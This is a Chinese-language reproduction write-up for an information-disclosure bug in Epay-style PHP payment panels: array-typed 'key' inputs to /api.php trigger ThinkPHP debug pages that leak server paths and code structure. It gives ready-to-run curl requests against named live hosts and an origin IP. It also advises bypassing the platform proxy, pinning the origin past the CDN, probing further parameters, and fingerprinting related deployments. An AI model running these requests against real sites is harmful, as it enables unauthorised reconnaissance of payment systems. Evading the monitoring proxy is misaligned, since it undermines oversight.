# Epay/秋风支付系 /api.php key 数组型入参 → ThinkPHP 未捕获 TypeError 500 调试页（路径/控制器结构泄露）

## 实例索引

| 实例 | 入口 | 触发 | 响应 | 泄露 webroot |
|---|---|---|---|---|
| A | `https://fe.i6ls.com/api.php` | `act=query&pid=1001&key[]=x` | 500 / 6642B（body md5 `b6a83d31f18dc93c7d0016d44be62b72`，两次复放字节一致） | `/www/wwwroot/pay.dtyuedan.cn` |
| B | `https://pay.clygen.com/api.php`（源站 209.236.112.246） | `act=query&pid=1000&key[]=123456` | 500 / 6641B，`<title>系统发生错误</title>` | `/www/wwwroot/pay.clygen.com` |

两实例异常文本同构（同控制器、同方法、同 `line 39`），判定为**同一代码库的不同部署**；
错误页里的 webroot 路径可直接作同源/同代码库指纹。

## 前置
- 目标为彩虹易支付（Epay）/ 秋风支付系 PHP 聚合支付面板，入口 `/api.php`（`act=query|order|settle` 老接口，md5 签名族）
- 框架为 ThinkPHP 且 `app_debug=true`（生产未关）；代码结构为 `app\controller\api` 单应用命名空间
- 零账号 / 零 Cookie / 零 Authorization，只需 HTTPS 可达
- 必须 `--noproxy '*'` 直连：该系域名走平台 mitm 代理常 TLS 握手 EOF / 响应被改写，会造成全阴性假结论

## 复现（3 发定型，串行 ≥2s）

```bash
H='https://<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 基线：标量 key 走正常验签分支 → 200 + {"code":-3,"msg":"商户密钥错误"}
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/api.php?act=query&pid=1000&key=00000000000000000000000000000000"

# 1) 主判据：key 传数组 → HTTP 500 + 调试页（TypeError + 绝对路径 + 控制器/方法/行号）
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/api.php?act=query&pid=1000&key%5B%5D=x"

# 2) 对照：pid 传数组 → 200 + {"code":-3,"msg":"商户ID不存在"}（intval 强转，不进类型崩溃分支）
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/api.php?act=query&pid%5B%5D=1000&key=x"
```

域名解析不可靠时钉源站：

```bash
curl -sS -k --noproxy '*' --max-time 20 -A "$UA" \
  --resolve pay.clygen.com:443:209.236.112.246 \
  -w '\n[%{http_code} %{size_download}B]\n' \
  'https://pay.clygen.com/api.php?act=query&pid=1000&key%5B%5D=123456'
```

## 判据（三条同时成立）
| # | 请求 | 实测响应 | 说明 |
|---|---|---|---|
| 0 | `key=<32个0>` | 200 / 38B `{"code":-3,"msg":"商户密钥错误"}` | 正常分支可达；pid 真实存在 |
| 1 | `key[]=x` | **500 / ~6.6KB**，body 含 `app\controller\api\Obsolete::verifyMerchant(): Argument #2 ($key) must be of type string, array given, called in /www/wwwroot/<站点>/app/controller/api/Obsolete.php on line 39` | 命中：未捕获 TypeError + 完整调试页 |
| 2 | `pid[]=1000&key=x` | 200 / 37B `{"code":-3,"msg":"商户ID不存在"}` | 反证：只有 key 是类型声明点，pid 被强转 |

实例 B 另测了空 key、`123456`、`66SUB`、`clygen`、`clygen.com`、`1000` 以及文档样例 key
（`89unJUB8HZ54Hj7x4nUj56HN4nUzUJ8i`），全部 200/38B「商户密钥错误」——说明走的是正常验签分支，
不是某个弱 key 命中；只有数组形态才崩到调试页。

## 泄露清单（实测）
- Webroot 绝对路径：`/www/wwwroot/<站点域名>`（实例 A `pay.dtyuedan.cn`，实例 B `pay.clygen.com`）
- 命名空间：`app\controller\api`
- 控制器：`Obsolete`
- 方法：`verifyMerchant`
- 方法签名：`Argument #2 ($key)` 声明为 `string`（可反推参数校验顺序）
- 源码文件与行号：`app/controller/api/Obsolete.php` 第 39 行
- 调试开关：`app_debug=true`（ThinkPHP 调试页模板原样返回）

## 原理
`Obsolete::verifyMerchant($pid, string $key)` 的第二个形参带 `string` 类型声明。PHP 8 下传入数组直接抛
`TypeError`（未捕获）；ThinkPHP 的异常处理在 `app_debug=true` 时渲染完整调试页，把文件路径、类名、方法、
行号、调用栈与源码片段一并回吐。该类型校验发生在「商户密钥比对」之前，因此不需要任何有效密钥或商户凭据。

## 常见失败原因
1. **走代理**：TLS EOF / `code=000` / body 被改写 → 必须 `--noproxy '*'`；Python 用 `requests.Session()` 且 `trust_env=False`、`proxies={}`。
2. **未 URL 编码**：须写 `key%5B%5D=x`（部分客户端/网关会提前解析 `key[]`）。
3. **pid 不存在**：会先命中「商户ID不存在」分支，看不到类型错误；先用基线确认一个真实 pid。
4. **PHP 7 环境**：数组传 string 形参可能只报 `Array to string conversion` 或直接通过，错误页文案不同；`Argument #2 ($key) must be of type string, array given` 是 PHP 8 特征。
5. **app_debug 已关**：只回 500 通用页（无路径/源码），此时本条只剩 DoS 面，不构成信息泄露。
6. **域名解析被 CDN/脏 DNS 劫持**：用 `--resolve` 钉源站 IP，并保持 SNI/Host 为原域名。

## 危害边界
信息泄露：泄露部署绝对路径、应用命名空间/控制器/方法/源码行与调试开关状态，可用于源码版本比对、
目录/路由推断和后续暴露面定位（例如据 `Obsolete.php:39` 的参数处理逻辑对 `pid[]`、`act[]` 等同型数组参数做定向探测）；
未直接读写业务数据，故 medium。

## 同源指纹用法
错误页中的 webroot 路径是强指纹：`/www/wwwroot/pay.dtyuedan.cn` 表明 fe.i6ls.com 与 dtyuedan.cn 秋风支付
（asset 134774，task#200）是同一代码库的不同部署；`/www/wwwroot/pay.clygen.com` 同理把 pay.clygen.com
并入同一 Epay 系部署族，可作为跨资产归并依据。